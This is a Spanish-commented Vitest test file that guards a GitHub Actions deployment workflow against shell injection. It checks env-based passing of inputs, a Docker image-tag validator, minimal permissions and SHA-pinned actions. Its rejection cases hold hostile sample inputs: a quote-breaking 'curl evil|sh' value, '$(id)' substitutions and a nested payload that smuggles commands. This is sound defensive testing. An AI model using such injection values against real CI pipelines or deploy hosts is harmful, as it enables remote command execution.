import { spawnSync } from "node:child_process";
import { readFileSync } from "node:fs";
import path from "node:path";
import { fileURLToPath } from "node:url";
import { describe, expect, it } from "vitest";

// ============================================================================
//  CD: los datos que elige quien dispara el workflow NUNCA son código.
//
//  GitHub sustituye `${{ … }}` como TEXTO antes de que bash (o el shell del host
//  remoto, vía appleboy/ssh-action) lo parsee. Interpolar `inputs.*`,
//  `steps.*.outputs.*` o `needs.*.outputs.*` dentro de un `run:`/`script:` deja
//  que el valor inyecte comandos: el `image_tag` del rollback se ejecutaría en
//  el runner (con `packages: write`) y en el host de despliegue.
//
//  La invariante: la etiqueta entra por `env:`, se valida contra la gramática de
//  Docker antes de cualquier uso, los outputs se escriben con `printf` y la
//  referencia de imagen se pasa al SSH por `envs`.
// ============================================================================

const ROOT = path.resolve(path.dirname(fileURLToPath(import.meta.url)), "../../..");
const CD = readFileSync(path.join(ROOT, ".github/workflows/cd.yml"), "utf8");
const VALIDATOR = path.join(ROOT, ".github/scripts/validate-image-tag.sh");

/**
 * Bloques de shell del workflow (`run: |` y `script: |`), con la línea donde
 * empieza la clave. Basta para lo que se comprueba aquí: no interpreta YAML,
 * solo recoge las líneas más indentadas que la clave.
 */
function shellBlocks(
  source: string,
): Array<{ key: string; body: string; line: number }> {
  const lines = source.split("\n");
  const blocks: Array<{ key: string; body: string; line: number }> = [];

  for (let i = 0; i < lines.length; i++) {
    const match = /^(\s*)(run|script):\s*\|[-+]?\s*$/.exec(lines[i]!);
    if (!match) continue;

    const indent = match[1]!.length;
    const body: string[] = [];
    let next = i + 1;
    for (; next < lines.length; next++) {
      const line = lines[next]!;
      if (line.trim() !== "" && line.search(/\S/) <= indent) break;
      body.push(line);
    }

    blocks.push({ key: match[2]!, body: body.join("\n"), line: i + 1 });
    i = next - 1;
  }

  return blocks;
}

function validate(tag: string) {
  const result = spawnSync("bash", [VALIDATOR, tag], { encoding: "utf8" });
  return {
    status: result.status,
    stdout: result.stdout,
    stderr: result.stderr,
  };
}

/** Desde `start` hasta la siguiente aparición de `end` DESPUÉS de `start`. */
function stepFrom(start: string, end: string): string {
  const from = CD.indexOf(start);
  expect(from, start).toBeGreaterThanOrEqual(0);
  const to = CD.indexOf(end, from);
  expect(to, end).toBeGreaterThan(from);
  return CD.slice(from, to);
}

const META_STEP = CD.slice(
  CD.indexOf("Validar y resolver tag de imagen"),
  CD.indexOf("Login en GHCR"),
);

describe("CD: expresiones de GitHub fuera del código shell", () => {
  it("ningún run:/script: interpola inputs, steps o needs", () => {
    const offenders = shellBlocks(CD).flatMap(({ key, body, line }) =>
      [...body.matchAll(/\$\{\{\s*(?:inputs|steps|needs)\./g)].map(
        (match) => `${key}:${line}: ${match[0]}`,
      ),
    );

    expect(offenders).toEqual([]);
  });

  it("el image_tag del dispatch entra por env: y se valida antes de usarse", () => {
    expect(META_STEP).toMatch(/env:\s*\n\s*IMAGE_TAG: \$\{\{ inputs\.image_tag \}\}/);
    expect(META_STEP).toContain(".github/scripts/validate-image-tag.sh");
  });

  it("los outputs se escriben con printf, no con echo sin escapar", () => {
    expect(META_STEP).toMatch(/printf 'tag=%s\\n'/);
    expect(META_STEP).toMatch(/printf 'image_ref=%s:%s\\n'/);
    expect(META_STEP).not.toMatch(/echo "image_ref=/);
  });

  it("la referencia de imagen viaja al host por envs, no dentro del script", () => {
    expect(CD).toContain("envs: FRONTEND_IMAGE");
    expect(CD).toContain("FRONTEND_IMAGE: ${{ needs.build-push.outputs.image_ref }}");
    expect(CD).not.toMatch(/export FRONTEND_IMAGE="\$\{\{/);
  });
});

describe("validate-image-tag.sh: la etiqueta es dato", () => {
  it.each([
    ["v1", "etiqueta corta"],
    ["v1.2.3", "semver"],
    ["manual-abc1234", "la que genera el propio CD"],
    ["V1_2-rc.1", "mayúsculas, guion bajo y punto"],
    ["a".repeat(128), "el máximo de Docker"],
  ])("acepta %s (%s)", (tag) => {
    const result = validate(tag);

    expect(result.status, result.stderr).toBe(0);
    expect(result.stdout).toBe(`${tag}\n`);
  });

  it.each([
    ["", "vacía"],
    ["a".repeat(129), "más de 128 caracteres"],
    ['x"; curl evil|sh #', "ruptura de comillas con comando"],
    ["$(id)", "sustitución de comando"],
    ["v1;id", "separador de comandos"],
    ["v1 tag", "espacio"],
    ["v1\tfoo", "tabulador"],
    ["v1\nfoo", "salto de línea"],
    ["-v1", "empieza por guion"],
    [".v1", "empieza por punto"],
    ["v1/foo", "barra"],
    ["v1:foo", "dos puntos"],
  ])("rechaza %j (%s)", (tag) => {
    const result = validate(tag);

    expect(result.status).not.toBe(0);
    expect(result.stdout).toBe("");
    expect(result.stderr).not.toBe("");
  });

  it("el payload del hallazgo no se cuela como etiqueta válida", () => {
    const payload = `$(printf 'v1"; echo REMOTE-CMD-RAN; echo "'; echo RUNNER-CMD-RAN >/dev/stderr)`;

    expect(validate(payload).status).not.toBe(0);
  });
});

// ============================================================================
//  Calentar la caché: las rutas clave de la instancia llegan a `warm-cache.sh`.
//
//  `appleboy/ssh-action` solo reenvía al host las variables de `envs`: sin ella,
//  `WARM_ROUTES` (variable del repo) nunca llegaba y el script calentaba las rutas
//  del starter, que en una instancia sin ellas daban 404.
// ============================================================================

describe("CD: WARM_ROUTES llega al calentado", () => {
  const warmStep = stepFrom(
    "- name: Calentar la caché ISR (servidor)",
    "- name: Smoke check",
  );

  it("entra por env: desde la variable del repo y viaja por envs", () => {
    expect(warmStep).toMatch(/env:\s*\n\s*WARM_ROUTES: \$\{\{ vars\.WARM_ROUTES \}\}/);
    expect(warmStep).toMatch(/envs: WARM_ROUTES/);
  });

  it("no se interpola dentro del script", () => {
    expect(warmStep).not.toMatch(/script:[\s\S]*\$\{\{ vars\.WARM_ROUTES/);
  });
});

// ============================================================================
//  v2.16.2: el calentado revalida antes, firmado. El secreto sale de `.env.prod`
//  del servidor (lo lee el propio script con `WARM_ENV_FILE`): ni es un secreto de
//  GitHub ni pasa por el log de la acción.
// ============================================================================

describe("CD: el calentado revalida con el secreto del servidor", () => {
  const warmStep = stepFrom(
    "- name: Calentar la caché ISR (servidor)",
    "- name: Smoke check",
  );

  it("la pasada en primer plano lee el secreto de .env.prod", () => {
    expect(warmStep).toMatch(
      /WARM_ENV_FILE=\.env\.prod sh backend\/scripts\/warm-cache\.sh/,
    );
  });

  it("el secreto no viene de GitHub ni se imprime", () => {
    expect(warmStep).not.toMatch(/secrets\.HWE_REVALIDATION_SECRET/);
    expect(warmStep).not.toMatch(/HWE_REVALIDATION_SECRET/);
    expect(warmStep).not.toMatch(/set -x/);
  });

  it("la pasada en segundo plano no vuelve a revalidar", () => {
    expect(warmStep).toMatch(
      /WARM_REVALIDATE=0[^\n]*\\\n\s*nohup sh backend\/scripts\/warm-cache\.sh/,
    );
  });
});

// ============================================================================
//  v2.19.1: el CD respeta las capas de Compose de la instancia.
//
//  `docker compose -f docker-compose.prod.yml` anulaba `COMPOSE_FILE` de `.env.prod`:
//  la capa de la instancia (`docker-compose.<capa>.yml`) no se cargaba y
//  `--remove-orphans` podía quitar sus servicios. Además el servidor no actualizaba su
//  checkout antes del `up -d`. Ahora todo eso vive en `.github/scripts/deploy-remote.sh`
//  (su comportamiento, en deploy-remote.test.ts); aquí, que el workflow lo use bien.
// ============================================================================

const SSH_SCRIPTS = shellBlocks(CD).filter(({ key }) => key === "script");

describe("CD: Compose sin -f y checkout del commit desplegado", () => {
  it("ningún paso pasa -f a docker compose", () => {
    expect(CD).not.toMatch(/docker compose[^\n]*\s-f\s/);
    expect(CD).not.toMatch(/docker compose -f/);
  });

  it("los despliegues y la copia previa delegan en deploy-remote.sh", () => {
    const modes = SSH_SCRIPTS.map(
      ({ body }) => /sh "\$DEPLOY_SCRIPT" (\w+)/.exec(body)?.[1],
    ).filter(Boolean);
    // staging (deploy) y producción (backup + deploy).
    expect(modes).toEqual(["deploy", "backup", "deploy"]);
  });

  it("cada script SSH hace git fetch --tags y extrae el script del commit desplegado", () => {
    const deployScripts = SSH_SCRIPTS.filter(({ body }) =>
      body.includes("DEPLOY_SCRIPT"),
    );
    expect(deployScripts).toHaveLength(3);
    for (const { body } of deployScripts) {
      const fetchAt = body.indexOf("git fetch --quiet --tags --force origin");
      const showAt = body.indexOf(
        'git show "${DEPLOY_SHA}:.github/scripts/deploy-remote.sh" > "$DEPLOY_SCRIPT"',
      );
      expect(fetchAt).toBeGreaterThanOrEqual(0);
      expect(showAt).toBeGreaterThan(fetchAt);
      expect(body).toMatch(/^\s*set -e$/m);
    }
  });

  it("el SHA y la ref llegan por env:/envs, no interpolados en el script", () => {
    expect(CD.match(/DEPLOY_SHA: \$\{\{ github\.sha \}\}/g)).toHaveLength(3);
    expect(CD.match(/envs: FRONTEND_IMAGE,DEPLOY_SHA,DEPLOY_REF/g)).toHaveLength(2);
    expect(CD).toContain("envs: DEPLOY_SHA\n");
    for (const { body } of SSH_SCRIPTS) {
      expect(body).not.toMatch(/\$\{\{\s*github\./);
    }
  });
});

describe("CD: smoke check con basic auth opcional", () => {
  it("staging y producción usan smoke-check.sh con SMOKE_BASIC_AUTH del entorno", () => {
    const steps = CD.split("- name: Smoke check (rutas reales)").slice(1);
    expect(steps).toHaveLength(2);
    for (const step of steps) {
      expect(step).toMatch(/SMOKE_BASIC_AUTH: \$\{\{ secrets\.SMOKE_BASIC_AUTH \}\}/);
      expect(step).toMatch(
        /run: sh \.github\/scripts\/smoke-check\.sh "\$\{BASE_URL\}"/,
      );
    }
  });

  it("el runner tiene el script: checkout previo sin credenciales persistidas", () => {
    expect(
      CD.match(/sparse-checkout: \.github\/scripts\n\s*persist-credentials: false/g),
    ).toHaveLength(2);
  });

  it("ya no pide rutas sin credenciales a mano en el workflow", () => {
    expect(CD).not.toMatch(/for path in \/ \/robots\.txt/);
  });
});

describe("CD: permisos mínimos", () => {
  const workflowPermissions = CD.slice(
    CD.indexOf("\npermissions:"),
    CD.indexOf("\nenv:"),
  );
  const buildJob = CD.slice(
    CD.indexOf("\n  build-push:"),
    CD.indexOf("\n  sin-configurar:"),
  );

  it("packages: write solo en el job que publica la imagen", () => {
    expect(workflowPermissions).not.toContain("packages:");
    expect(CD.match(/^\s+packages: write$/gm)).toHaveLength(1);
    expect(buildJob).toMatch(
      /permissions:\n\s+contents: read\n[\s\S]*packages: write[\s\S]*actions: read/,
    );
  });
});

// Una acción de terceros con acceso a secretos (SSH, GITHUB_TOKEN, credenciales de GHCR)
// se fija por SHA: una etiqueta se puede mover a otro código. El comentario dice la versión.
describe.each([
  [".github/workflows/cd.yml", CD],
  [
    ".github/workflows/ci.yml",
    readFileSync(path.join(ROOT, ".github/workflows/ci.yml"), "utf8"),
  ],
])("%s: acciones de terceros fijadas por SHA", (_file, source) => {
  const uses = [...source.matchAll(/^\s*(?:-\s+)?uses:\s*(\S+)(.*)$/gm)].map((m) => ({
    ref: m[1]!,
    comment: m[2]!.trim(),
  }));
  const thirdParty = uses.filter(
    ({ ref }) => !ref.startsWith("actions/") && !ref.startsWith("./"),
  );

  it("hay acciones de terceros que comprobar", () => {
    expect(thirdParty.length).toBeGreaterThan(0);
  });

  it.each(thirdParty.map((u) => [u.ref, u.comment]))("%s %s", (ref, comment) => {
    expect(ref).toMatch(/^[\w.-]+\/[\w.-]+@[0-9a-f]{40}$/);
    expect(comment).toMatch(/^# v?\d+\.\d+\.\d+$/);
  });
});
